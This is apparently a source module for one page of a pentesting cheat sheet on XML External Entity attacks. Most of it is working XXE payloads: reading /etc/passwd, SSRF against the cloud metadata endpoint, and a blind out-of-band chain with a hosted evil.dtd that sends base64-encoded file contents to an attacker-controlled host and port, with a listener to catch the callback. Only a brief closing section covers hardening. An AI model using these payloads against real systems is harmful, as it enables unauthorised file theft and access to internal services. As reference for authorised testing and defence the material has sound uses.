import { h2, h3, p, cmd, code, note } from '../../lib.mjs';

export default {
  slug: 'web_attack/xml_external_entity',
  title: 'XML External Entity (XXE)',
  eyebrow: '<!ENTITY xxe SYSTEM "file:///etc/passwd">',
  lead: 'Abuse an XML parser that resolves external entities to read files, reach internal services (SSRF), or exfiltrate data out-of-band.',
  body: [
    h2('Where to look'),
    p('Any endpoint that accepts XML: SOAP, SAML, `Content-Type: application/xml`, SVG/DOCX uploads, RSS imports. Send a normal request through Burp, then add a `DOCTYPE`.'),

    h2('File read (in-band)'),
    p('Define an external entity and reference it where a value is reflected back:'),
    code('<?xml version="1.0"?>\n<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n<data>&xxe;</data>', 'xml'),
    note('If the file contains `<`/`&` or is large, wrap it with the PHP base64 filter: `php://filter/convert.base64-encode/resource=/etc/passwd`.'),

    h2('SSRF via XXE'),
    code('<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>', 'xml'),

    h2('Blind / out-of-band (OOB)'),
    p('No reflection? Exfiltrate to a server you control using an external DTD.'),
    p('Host `evil.dtd`:'),
    code('<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">\n<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'http://$local_ip:$local_port/?x=%file;\'>">\n%eval; %exfil;', 'xml'),
    p('Then submit:'),
    code('<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://$local_ip:$local_port/evil.dtd"> %xxe; ]>', 'xml'),
    cmd('python3 -m http.server $local_port', { note: 'catch the callback' }),

    h2('Hardening (blue side)'),
    p('Disable DOCTYPE / external entity resolution in the parser (e.g. `libxml_disable_entity_loader(true)`, `FEATURE_SECURE_PROCESSING`). Prefer JSON, or a hardened XML config that forbids DTDs.'),
  ],
};
